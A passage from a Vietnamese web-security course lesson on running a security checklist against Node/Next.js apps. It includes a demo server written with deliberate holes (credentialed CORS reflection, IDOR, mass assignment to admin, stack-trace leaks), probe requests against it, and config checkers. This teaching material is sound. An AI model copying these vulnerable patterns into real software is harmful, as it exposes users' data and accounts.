[PASS] CHK-06 No wildcard CORS paired with credentials
[PASS] CHK-07 .gitignore excludes .env files
Summary: 7/7 checks passed.</div>

<p>Kết quả rất gọn và rõ: ngay cả một thành viên mới vào nhóm ngày đầu cũng thấy đúng tên tệp, đúng số dòng, đúng nhóm OWASP và hướng sửa. Lưu ý về <code>CHK-07</code>: kiểm tra <code>.gitignore</code> bằng regex chỉ là cách ước lượng nhanh (một mẫu quá hẹp như <code>^&#92;.env(&#92;.&#92;*)?$</code> sẽ báo <code>FAIL</code> oan với các dòng phổ biến như <code>.env*</code> hay <code>*.env</code>, còn regex cũng không hiểu quy tắc phủ định như <code>!.env</code> hay <code>.gitignore</code> ở thư mục cha); trong kho Git thật, lệnh kiểm chuẩn là <code>git check-ignore -v .env .env.local</code> vì chính Git tự tính luật bỏ qua. Khi cần phân tích tĩnh sâu hơn theo cây cú pháp (AST) để lần theo luồng biến qua nhiều hàm, bạn sẽ kết hợp thêm Semgrep và CodeQL ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>.</p>

<h3>5. Thực hành Bước 2: Chạy checklist kiểm trực tiếp HTTP, phân quyền và phiên trên 127.0.0.1</h3>
<p>Quét tĩnh mã nguồn có một điểm mù lớn: <strong>nó không nhìn thấy máy chủ phản ứng thế nào khi nhận request HTTP thật.</strong> Grep không thể báo cho bạn biết <code>GET /api/orders/1002</code> đang trả dữ liệu đơn hàng của người khác (IDOR), <code>PATCH /api/profile</code> đang chấp nhận <code>"role": "admin"</code> (gán hàng loạt), đổi mật khẩu xong token cũ vẫn sống, hay một lỗi sập bất ngờ đang làm lộ chuỗi kết nối PostgreSQL ra phản hồi JSON.</p>
<p>Demo 2 dựng hai máy chủ HTTP Node thật trên <code>127.0.0.1</code> — bản cố ý có lỗ ở cổng <code>18551</code> và bản đã vá ở cổng <code>18552</code> — rồi chạy đúng tám phép kiểm thời gian chạy (<em>runtime checks</em>) lên cả hai trước khi đóng sạch hai server:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/02-live-http-checklist.mjs</span>
<span class="tok-comment">// Checklist HTTP chạy trực tiếp hoàn toàn trên 127.0.0.1 (cổng 18551 &amp; 18552).</span>
<span class="tok-comment">// So sánh một server Node cố ý có lỗ với một server Node đã cứng hoá.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT_VULN = 18551;
const PORT_SAFE = 18552;
const MAX_BODY_BYTES = 1024; <span class="tok-comment">// Giới hạn 1 KB cho demo kiểm nhanh</span>

function makeState() {
  return {
    users: {
      'an@fpt.demo': { id: 'u-101', password: 'OldPassword!2026', role: 'student', displayName: 'An', roleVersion: 1 },
      'binh@fpt.demo': { id: 'u-102', password: 'BinhPassword!2026', role: 'student', displayName: 'Binh', roleVersion: 1 },
    },
    orders: {
      '1001': { orderId: '1001', ownerId: 'u-101', item: 'Room A201 booking' },
      '1002': { orderId: '1002', ownerId: 'u-102', item: 'Room B305 booking (private)' },
    },
    tokens: new Map(), <span class="tok-comment">// token -&gt; { userId, roleVersion }</span>
  };
}

function readBody(req, limitBytes) {
  return new Promise((resolve, reject) =&gt; {
    let bytes = 0;
    let raw = '';
    req.on('data', (chunk) =&gt; {
      bytes += chunk.length;
      if (limitBytes &amp;&amp; bytes &gt; limitBytes) {
        reject(new Error('PAYLOAD_TOO_LARGE'));
        req.destroy();
        return;
      }
      raw += chunk;
    });
    req.on('end', () =&gt; resolve(raw));
    req.on('error', reject);
  });
}

function createApp({ hardened }) {
  const state = makeState();
  const ALLOWED_ORIGINS = new Set(['https://app.example.local']);

  function findUserById(uid) {
    return Object.values(state.users).find((u) =&gt; u.id === uid);
  }

  return http.createServer(async (req, res) =&gt; {
    const requestId = 'req-' + crypto.randomBytes(3).toString('hex');
    const url = new URL(req.url, 'http://127.0.0.1');
    const origin = req.headers.origin;

    <span class="tok-comment">// 1. Header bảo mật &amp; CORS</span>
    if (!hardened) {
      res.setHeader('X-Powered-By', 'Express');
      if (origin) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
      }
    } else {
      res.setHeader('X-Content-Type-Options', 'nosniff');
      res.setHeader('X-Frame-Options', 'DENY');
      res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
      res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');
      if (origin &amp;&amp; ALLOWED_ORIGINS.has(origin)) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
        res.setHeader('Vary', 'Origin');
      }
    }

    <span class="tok-comment">// Đọc body có giới hạn kích thước ở bản đã vá</span>
    let body = {};
    if (req.method === 'POST' || req.method === 'PATCH') {
      try {
        const raw = await readBody(req, hardened ? MAX_BODY_BYTES : 0);
        body = raw ? JSON.parse(raw) : {};
      } catch (err) {
        if (err.message === 'PAYLOAD_TOO_LARGE') {
          res.writeHead(413, { 'content-type': 'application/json' });
          return res.end(JSON.stringify({ error: 'PAYLOAD_TOO_LARGE', requestId }));
        }
        res.writeHead(400, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'INVALID_JSON', requestId }));
      }
    }

    <span class="tok-comment">// Hàm đọc phiên đăng nhập</span>
    function getSession() {
      const auth = req.headers.authorization || '';
      const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
      const entry = state.tokens.get(token);
      if (!entry) return null;
      const user = findUserById(entry.userId);
      if (!user) return null;
      if (hardened &amp;&amp; entry.roleVersion !== user.roleVersion) {
        return { revoked: true };
      }
      return { user, token };
    }

    <span class="tok-comment">// Tuyến đăng nhập</span>
    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/login') {
      const user = state.users[body.email];
      if (!user || user.password !== body.password) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'INVALID_CREDENTIALS', requestId }));
      }
      const token = crypto.randomBytes(16).toString('hex');
      state.tokens.set(token, { userId: user.id, roleVersion: user.roleVersion });
      const cookie = hardened
        ? &#96;sid=&#36;{token}; HttpOnly; SameSite=Lax; Path=/&#96;
        : &#96;sid=&#36;{token}; Path=/&#96;;
      res.setHeader('Set-Cookie', cookie);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, token, userId: user.id }));
    }

    <span class="tok-comment">// Tuyến đổi mật khẩu (tăng roleVersion ở cả hai bản)</span>
    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/change-password') {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      session.user.password = body.newPassword;
      session.user.roleVersion += 1; <span class="tok-comment">// Cả hai đều tăng, nhưng chỉ bản vá mới kiểm khi đọc phiên!</span>
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, roleVersion: session.user.roleVersion }));
    }

    <span class="tok-comment">// Tuyến kiểm phiên (/api/me)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') {
      const session = getSession();
      if (!session) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      if (session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'SESSION_REVOKED', requestId }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ id: session.user.id, role: session.user.role, displayName: session.user.displayName }));
    }

    <span class="tok-comment">// Tuyến đọc đơn hàng (kiểm IDOR)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      const orderId = url.pathname.split('/').pop();
      const order = state.orders[orderId];
      if (!order) {
        res.writeHead(404, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
      }
      if (hardened &amp;&amp; order.ownerId !== session.user.id) {
        res.writeHead(403, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'FORBIDDEN_NOT_OWNER', requestId }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(order));
    }

    <span class="tok-comment">// Tuyến cập nhật hồ sơ (kiểm gán hàng loạt)</span>
    if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      if (!hardened) {
        Object.assign(session.user, body); <span class="tok-comment">// Có lỗ: nhận luôn role="admin"!</span>
      } else if (typeof body.displayName === 'string') {
        session.user.displayName = body.displayName.slice(0, 50); <span class="tok-comment">// Chỉ nhận trường trong danh sách trắng</span>
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ id: session.user.id, role: session.user.role, displayName: session.user.displayName }));
    }

    <span class="tok-comment">// Tuyến giả lập lỗi nội bộ (kiểm lộ stack trace / DSN)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname === '/api/debug-crash') {
      const err = new Error('ECONNREFUSED postgres://admin:supersecret@10.0.0.5:5432/labflow');
      res.writeHead(500, { 'content-type': 'application/json' });
      if (!hardened) {
        return res.end(JSON.stringify({ error: err.message, stack: err.stack }));
      }
      return res.end(JSON.stringify({ error: 'INTERNAL_SERVER_ERROR', requestId }));
    }

    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
  });
}

async function runHttpChecklist(label, base) {
  console.log(&#96;&#92;n=== RUNTIME CHECKLIST: &#36;{label} (&#36;{base}) ===&#96;);
  let passed = 0;
  const total = 8;

  function report(id, title, ok, detail) {
    if (ok) passed++;
    console.log(&#96;[&#36;{ok ? 'PASS' : 'FAIL'}] &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  }

  <span class="tok-comment">// 1. Đăng nhập &amp; kiểm cờ cookie + header bảo mật</span>
  const loginRes = await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', origin: 'https://evil.example' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'OldPassword!2026' }),
  });
  const loginData = await loginRes.json();
  const token = loginData.token;

  const hasNosniff = loginRes.headers.get('x-content-type-options') === 'nosniff';
  const hasFrameGuard = Boolean(loginRes.headers.get('x-frame-options')) ||
    (loginRes.headers.get('content-security-policy') || '').includes('frame-ancestors');
  const hidesPoweredBy = !loginRes.headers.get('x-powered-by');
  report('RT-01', 'Security headers &amp; no X-Powered-By', hasNosniff &amp;&amp; hasFrameGuard &amp;&amp; hidesPoweredBy,
    &#96;nosniff=&#36;{hasNosniff}, frameGuard=&#36;{hasFrameGuard}, hidesPoweredBy=&#36;{hidesPoweredBy}&#96;);

  const setCookie = loginRes.headers.get('set-cookie') || '';
  const cookieOk = /HttpOnly/i.test(setCookie) &amp;&amp; /SameSite=(Lax|Strict)/i.test(setCookie);
  report('RT-02', 'Session cookie flags (HttpOnly + SameSite)', cookieOk, &#96;Set-Cookie="&#36;{setCookie.replace(/sid=[^;]+/, 'sid=&lt;redacted&gt;')}"&#96;);

  <span class="tok-comment">// 3. Kiểm phản chiếu CORS với Origin lạ</span>
  const acao = loginRes.headers.get('access-control-allow-origin');
  const acac = loginRes.headers.get('access-control-allow-credentials');
  const corsOk = !(acao === 'https://evil.example' &amp;&amp; acac === 'true');
  report('RT-03', 'CORS rejects untrusted Origin with credentials', corsOk, &#96;ACAO=&#36;{acao || 'none'}, ACAC=&#36;{acac || 'none'}&#96;);

  <span class="tok-comment">// 4. Kiểm chặn truy cập chưa đăng nhập</span>
  const anonRes = await fetch(&#96;&#36;{base}/api/orders/1001&#96;);
  report('RT-04', 'Protected route requires authentication', anonRes.status === 401, &#96;HTTP &#36;{anonRes.status}&#96;);

  <span class="tok-comment">// 5. Kiểm IDOR / BOLA (u-101 đòi xem đơn 1002 của u-102)</span>
  const idorRes = await fetch(&#96;&#36;{base}/api/orders/1002&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  report('RT-05', 'IDOR/BOLA ownership check on /api/orders/1002', idorRes.status === 403, &#96;HTTP &#36;{idorRes.status}&#96;);

  <span class="tok-comment">// 6. Kiểm gán hàng loạt (cố gửi role=admin)</span>
  const patchRes = await fetch(&#96;&#36;{base}/api/profile&#96;, {
    method: 'PATCH',
    headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify({ displayName: 'An Nguyen', role: 'admin' }),
  });
  const patchData = await patchRes.json();
  report('RT-06', 'Mass assignment blocks role escalation', patchData.role === 'student', &#96;returned role="&#36;{patchData.role}"&#96;);

  <span class="tok-comment">// 7. Kiểm rò lỗi nội bộ &amp; giới hạn kích thước body</span>
  const errRes = await fetch(&#96;&#36;{base}/api/debug-crash&#96;);
  const errText = await errRes.text();
  const noLeak = !errText.includes('postgres://') &amp;&amp; !errText.includes('at Server.');
  let payloadBlocked = false;
  try {
    const bigRes = await fetch(&#96;&#36;{base}/api/profile&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ filler: 'A'.repeat(2048) }),
    });
    payloadBlocked = bigRes.status === 413;
  } catch {
    <span class="tok-comment">// Server bản vá có thể đóng kết nối ngay sau khi từ chối luồng body quá cỡ</span>
    payloadBlocked = true;
  }
  report('RT-07', 'Safe error response (no stack/DSN leak) &amp; body size limit', noLeak &amp;&amp; payloadBlocked,
    &#96;noLeak=&#36;{noLeak}, oversizedBlocked=&#36;{payloadBlocked}&#96;);

  <span class="tok-comment">// 8. Kiểm thu hồi phiên sau khi đổi mật khẩu</span>
  await fetch(&#96;&#36;{base}/api/change-password&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify({ newPassword: 'NewPassword!2026' }),
  });
  const afterPwdRes = await fetch(&#96;&#36;{base}/api/me&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  const afterPwdData = await afterPwdRes.json();
  report('RT-08', 'Old token revoked after password change', afterPwdRes.status === 401,
    &#96;HTTP &#36;{afterPwdRes.status} (&#36;{afterPwdData.error || 'still active'})&#96;);

  console.log(&#96;Summary (&#36;{label}): &#36;{passed}/&#36;{total} runtime checks passed.&#96;);
}

const vulnServer = createApp({ hardened: false });
const safeServer = createApp({ hardened: true });

await new Promise((r) =&gt; vulnServer.listen(PORT_VULN, '127.0.0.1', r));
await new Promise((r) =&gt; safeServer.listen(PORT_SAFE, '127.0.0.1', r));

try {
  await runHttpChecklist('Vulnerable API', &#96;http://127.0.0.1:&#36;{PORT_VULN}&#96;);
  await runHttpChecklist('Hardened API', &#96;http://127.0.0.1:&#36;{PORT_SAFE}&#96;);
} finally {
  vulnServer.close();
  safeServer.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-1-checklist/02-live-http-checklist.mjs</code> và đối chiếu hai bảng kết quả cạnh nhau:</p>
<div class="out">=== RUNTIME CHECKLIST: Vulnerable API (http://127.0.0.1:18551) ===
[FAIL] RT-01 Security headers &amp; no X-Powered-By -&gt; nosniff=false, frameGuard=false, hidesPoweredBy=false
[FAIL] RT-02 Session cookie flags (HttpOnly + SameSite) -&gt; Set-Cookie="sid=&lt;redacted&gt;; Path=/"
[FAIL] RT-03 CORS rejects untrusted Origin with credentials -&gt; ACAO=https://evil.example, ACAC=true
[PASS] RT-04 Protected route requires authentication -&gt; HTTP 401
[FAIL] RT-05 IDOR/BOLA ownership check on /api/orders/1002 -&gt; HTTP 200
[FAIL] RT-06 Mass assignment blocks role escalation -&gt; returned role="admin"
[FAIL] RT-07 Safe error response (no stack/DSN leak) &amp; body size limit -&gt; noLeak=false, oversizedBlocked=false
[FAIL] RT-08 Old token revoked after password change -&gt; HTTP 200 (still active)
Summary (Vulnerable API): 1/8 runtime checks passed.

=== RUNTIME CHECKLIST: Hardened API (http://127.0.0.1:18552) ===
[PASS] RT-01 Security headers &amp; no X-Powered-By -&gt; nosniff=true, frameGuard=true, hidesPoweredBy=true
[PASS] RT-02 Session cookie flags (HttpOnly + SameSite) -&gt; Set-Cookie="sid=&lt;redacted&gt;; HttpOnly; SameSite=Lax; Path=/"
[PASS] RT-03 CORS rejects untrusted Origin with credentials -&gt; ACAO=none, ACAC=none
[PASS] RT-04 Protected route requires authentication -&gt; HTTP 401
[PASS] RT-05 IDOR/BOLA ownership check on /api/orders/1002 -&gt; HTTP 403
[PASS] RT-06 Mass assignment blocks role escalation -&gt; returned role="student"
[PASS] RT-07 Safe error response (no stack/DSN leak) &amp; body size limit -&gt; noLeak=true, oversizedBlocked=true
[PASS] RT-08 Old token revoked after password change -&gt; HTTP 401 (SESSION_REVOKED)
Summary (Hardened API): 8/8 runtime checks passed.</div>

<p>Nhìn kỹ <code>RT-04</code> so với <code>RT-05</code> và <code>RT-08</code> trên bản có lỗ: <code>RT-04</code> thực sự <strong>ĐẠT (PASS)</strong>! Đó chính là cái bẫy khiến nhiều sinh viên và dev chủ quan khi thử bằng tay — thấy chưa đăng nhập bị trả <code>401</code> liền nghĩ phần bảo mật đã xong, nhưng chưa bao giờ thử đọc dữ liệu người khác (<code>RT-05</code>), nhét thêm <code>role: "admin"</code> (<code>RT-06</code>), hay dùng lại token cũ sau khi đổi mật khẩu (<code>RT-08</code>). Lưu ý thêm: khi chạy trên HTTPS thật ở production, <code>RT-02</code> cần kiểm thêm cờ <code>Secure</code> trong <code>Set-Cookie</code> và header <code>Strict-Transport-Security</code> (HSTS).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chỉ kiểm header trên <code>http://localhost:3000</code> mà quên tầng <code>nginx</code>.</strong> Khi triển khai Node + Next.js đứng sau <code>nginx</code> trên VPS (<a href="/courses/nginx">khoá Nginx</a>), ba lỗi âm thầm rất hay xảy ra ngoài production:</p>
<ul>
<li><strong>Mất kế thừa <code>add_header</code>:</strong> chỉ cần thêm MỘT chỉ thị <code>add_header</code> (chẳng hạn <code>Cache-Control</code>) bên trong một khối <code>location</code>, <code>nginx</code> sẽ tự động xoá sạch mọi <code>add_header</code> bạn đã khai ở khối <code>server</code> cha.</li>
<li><strong>Thiếu từ khoá <code>always</code>:</strong> nếu không có <code>always</code>, <code>nginx</code> sẽ bỏ qua các header bảo mật ở những phản hồi lỗi <code>4xx</code>/<code>5xx</code>.</li>
<li><strong>Chỉ có hiệu lực trên HTTPS:</strong> cookie gắn cờ <code>Secure</code> và header <code>Strict-Transport-Security</code> (HSTS) không hoạt động trên <code>http://localhost</code> thuần.</li>
</ul>
<p>Luôn chạy <code>curl -sI</code> vào URL HTTPS công khai (hoặc staging sau <code>nginx</code>) và dùng chung một tệp snippet header:</p></div>

<pre><code class="language-text"><span class="tok-comment"># SAI: thêm add_header trong location làm biến mất mọi add_header ở tầng server cha</span>
server {
  add_header X-Frame-Options "DENY" always;
  add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
  location /_next/static/ {
    add_header Cache-Control "public, max-age=31536000, immutable"; <span class="tok-comment"># X-Frame-Options &amp; HSTS biến mất tại đây!</span>
  }
}

<span class="tok-comment"># ĐÚNG: include chung một tệp snippet (có always;) trong mọi location có gọi add_header</span>
location /_next/static/ {
  include snippets/sec-headers.conf; <span class="tok-comment"># lặp lại add_header ... always; (áp dụng cả cho lỗi 4xx/5xx)</span>
  add_header Cache-Control "public, max-age=31536000, immutable";
}</code></pre>

<h3>6. Thực hành Bước 3: Kiểm cấu hình Next.js, chuỗi cung ứng, Docker và biến checklist thành cổng CI</h3>
<p>Ngoài mã route API, ứng dụng Node + Next.js hiện đại còn bốn nhóm rủi ro ở tầng cấu hình và triển khai hay bị sót nhất khi review: mở rộng <code>images.remotePatterns</code> (danh sách host ảnh ngoài mà Next.js được phép tải về và proxy) với <code>hostname: "**"</code> trong <code>next.config</code> khiến bộ tối ưu ảnh trở thành điểm proxy/SSRF mở, <strong>Server Action</strong> (hàm <code>"use server"</code> chạy trên server và được client gọi như endpoint <code>POST</code> công khai) thiếu chốt kiểm phiên, khai báo phiên bản gói trôi nổi (<code>latest</code>, <code>*</code>) hoặc thiếu <code>package-lock.json</code>, và <code>Dockerfile</code> chạy dưới quyền <code>root</code> hoặc sao chép cả <code>.env</code> vào tầng ảnh (<a href="/courses/docker">khoá Docker</a>).</p>
<p>Demo 3 chạy bốn mục kiểm Next.js và triển khai trên dự án cẩu thả rồi đối chiếu với bản đã cứng hoá:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</span>
<span class="tok-comment">// Checklist thực thi được cho cấu hình Next.js, xác thực Server Actions, chuỗi cung ứng npm và Dockerfile.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

function checkNextAndOps(rootDir) {
  let passed = 0;
  const total = 4;

  function report(id, name, issues) {
    if (issues.length === 0) {
      passed++;
      console.log(&#96;[PASS] &#36;{id} &#36;{name}&#96;);
    } else {
      console.log(&#96;[FAIL] &#36;{id} &#36;{name}&#96;);
      for (const i of issues) console.log(&#96;       -&gt; &#36;{i}&#96;);
    }
  }

  <span class="tok-comment">// 1. Cứng hoá next.config.mjs</span>
  const nextCfgIssues = [];
  const cfgPath = path.join(rootDir, 'next.config.mjs');
  if (!fs.existsSync(cfgPath)) {
    nextCfgIssues.push('Missing next.config.mjs');
  } else {
    const cfg = fs.readFileSync(cfgPath, 'utf8');
    if (!/poweredByHeader&#92;s*:&#92;s*false/.test(cfg)) nextCfgIssues.push('poweredByHeader: false is not set');
    if (/hostname&#92;s*:&#92;s*['"]&#92;*&#92;*['"]/.test(cfg)) nextCfgIssues.push('images.remotePatterns allows wildcard hostname "**" (SSRF/proxy abuse risk)');
    if (!/async&#92;s+headers&#92;s*&#92;(/.test(cfg)) nextCfgIssues.push('No headers() security header config found in next.config.mjs');
  }
  report('OPS-01', 'Next.js config hardening (poweredByHeader, remotePatterns, headers)', nextCfgIssues);

  <span class="tok-comment">// 2. Server Actions tự kiểm xác thực bên trong hàm (không chỉ dựa vào middleware.ts)</span>
  const actionIssues = [];
  const actionPath = path.join(rootDir, 'app/actions/bookings.ts');
  if (fs.existsSync(actionPath)) {
    const src = fs.readFileSync(actionPath, 'utf8');
    const isServerAction = /['"]use server['"]/.test(src);
    const hasAuthCheck = /&#92;b(requireSession|getServerSession|verifyAuth)&#92;s*&#92;(/.test(src);
    if (isServerAction &amp;&amp; !hasAuthCheck) {
      actionIssues.push('app/actions/bookings.ts has "use server" mutation without an explicit auth check inside the action');
    }
  }
  report('OPS-02', 'Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)', actionIssues);

  <span class="tok-comment">// 3. Vệ sinh chuỗi cung ứng &amp; lockfile</span>
  const depIssues = [];
  if (!fs.existsSync(path.join(rootDir, 'package-lock.json'))) {
    depIssues.push('Missing package-lock.json (npm ci cannot guarantee reproducible installs)');
  }
  const pkg = JSON.parse(fs.readFileSync(path.join(rootDir, 'package.json'), 'utf8'));
  for (const [dep, ver] of Object.entries({ ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}) })) {
    if (ver === '*' || ver === 'latest') {
      depIssues.push(&#96;Floating dependency range "&#36;{dep}": "&#36;{ver}"&#96;);
    }
  }
  if (!pkg.engines?.node) {
    depIssues.push('package.json does not pin engines.node');
  }
  report('OPS-03', 'Lockfile, pinned dependency ranges &amp; Node version', depIssues);

  <span class="tok-comment">// 4. Cứng hoá Dockerfile</span>
  const dockerIssues = [];
  const dfPath = path.join(rootDir, 'Dockerfile');
  if (!fs.existsSync(dfPath)) {
    dockerIssues.push('Missing Dockerfile');
  } else {
    const df = fs.readFileSync(dfPath, 'utf8');
    if (/^FROM&#92;s+&#92;S+:latest&#92;b/m.test(df)) dockerIssues.push('Base image uses mutable :latest tag');
    const userLines = [...df.matchAll(/^USER&#92;s+(&#92;S+)/gm)];
    const lastUser = userLines.at(-1)?.[1];
    if (!lastUser || /^(root|0)(:|$)/.test(lastUser)) {
      dockerIssues.push('Container runs as root (final USER directive missing or root)');
    }
    const diPath = path.join(rootDir, '.dockerignore');
    if (!fs.existsSync(diPath) || !/^&#92;.env/m.test(fs.readFileSync(diPath, 'utf8'))) {
      dockerIssues.push('.dockerignore missing or does not exclude .env files');
    }
  }
  report('OPS-04', 'Dockerfile hardening (pinned tag, non-root USER, .dockerignore)', dockerIssues);

  console.log(&#96;Summary: &#36;{passed}/&#36;{total} Next.js &amp; deployment checks passed.&#96;);
}

function writeTree(baseDir, tree) {
  for (const [rel, content] of Object.entries(tree)) {
    const full = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-1-ops-'));
try {
  const sloppy = path.join(tmpRoot, 'sloppy-nextjs');
  writeTree(sloppy, {
    'next.config.mjs': 'export default {&#92;n  images: { remotePatterns: [{ protocol: "https", hostname: "**" }] },&#92;n};&#92;n',
    'app/actions/bookings.ts': '"use server";&#92;nexport async function deleteBooking(id: string) {&#92;n  // Relies only on middleware.ts!&#92;n  return { deleted: id };&#92;n}&#92;n',
    'package.json': JSON.stringify({ name: 'demo', dependencies: { next: 'latest', zod: '*' } }, null, 2),
    'Dockerfile': 'FROM node:latest&#92;nWORKDIR /app&#92;nCOPY . .&#92;nRUN npm install&#92;nCMD ["npm", "start"]&#92;n',
  });

  const hardened = path.join(tmpRoot, 'hardened-nextjs');
  writeTree(hardened, {
    'next.config.mjs': [
      'export default {',
      '  poweredByHeader: false,',
      '  images: { remotePatterns: [{ protocol: "https", hostname: "media.example.local" }] },',
      '  async headers() {',
      '    return [{ source: "/(.*)", headers: [{ key: "X-Content-Type-Options", value: "nosniff" }] }];',
      '  },',
      '};',
    ].join('&#92;n'),
    'app/actions/bookings.ts': [
      '"use server";',
      'import { requireSession } from "@/lib/auth";',
      'export async function deleteBooking(id: string) {',
      '  const user = await requireSession();',
      '  return { deleted: id, actor: user.id };',
      '}',
    ].join('&#92;n'),
    'package.json': JSON.stringify({ name: 'demo', engines: { node: '&gt;=22.13.0' }, dependencies: { next: '15.2.4', zod: '3.24.2' } }, null, 2),
    'package-lock.json': '{"name":"demo","lockfileVersion":3}&#92;n',
    '.dockerignore': 'node_modules&#92;n.git&#92;n.env&#92;n.env.*&#92;n',
    <span class="tok-comment">// Dockerfile minh hoạ rút gọn; thực tế Next.js dùng multi-stage: build với devDeps, stage cuối --omit=dev</span>
    'Dockerfile': 'FROM node:22.14-alpine&#92;nWORKDIR /app&#92;nCOPY package*.json ./&#92;nRUN npm ci --omit=dev --ignore-scripts&#92;nCOPY --chown=node:node . .&#92;nUSER node&#92;nCMD ["node", "server.js"]&#92;n',
  });

  console.log('=== CHECK 1: Sloppy Next.js + Docker project ===');
  checkNextAndOps(sloppy);

  console.log('&#92;n=== CHECK 2: Hardened Next.js + Docker project ===');
  checkNextAndOps(hardened);
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</code>:</p>
<div class="out">=== CHECK 1: Sloppy Next.js + Docker project ===
[FAIL] OPS-01 Next.js config hardening (poweredByHeader, remotePatterns, headers)
       -&gt; poweredByHeader: false is not set
       -&gt; images.remotePatterns allows wildcard hostname "**" (SSRF/proxy abuse risk)
       -&gt; No headers() security header config found in next.config.mjs
[FAIL] OPS-02 Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)
       -&gt; app/actions/bookings.ts has "use server" mutation without an explicit auth check inside the action
[FAIL] OPS-03 Lockfile, pinned dependency ranges &amp; Node version
       -&gt; Missing package-lock.json (npm ci cannot guarantee reproducible installs)
       -&gt; Floating dependency range "next": "latest"
       -&gt; Floating dependency range "zod": "*"
       -&gt; package.json does not pin engines.node
[FAIL] OPS-04 Dockerfile hardening (pinned tag, non-root USER, .dockerignore)
       -&gt; Base image uses mutable :latest tag
       -&gt; Container runs as root (final USER directive missing or root)
       -&gt; .dockerignore missing or does not exclude .env files
Summary: 0/4 Next.js &amp; deployment checks passed.

=== CHECK 2: Hardened Next.js + Docker project ===
[PASS] OPS-01 Next.js config hardening (poweredByHeader, remotePatterns, headers)
[PASS] OPS-02 Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)
[PASS] OPS-03 Lockfile, pinned dependency ranges &amp; Node version
[PASS] OPS-04 Dockerfile hardening (pinned tag, non-root USER, .dockerignore)
Summary: 4/4 Next.js &amp; deployment checks passed.</div>

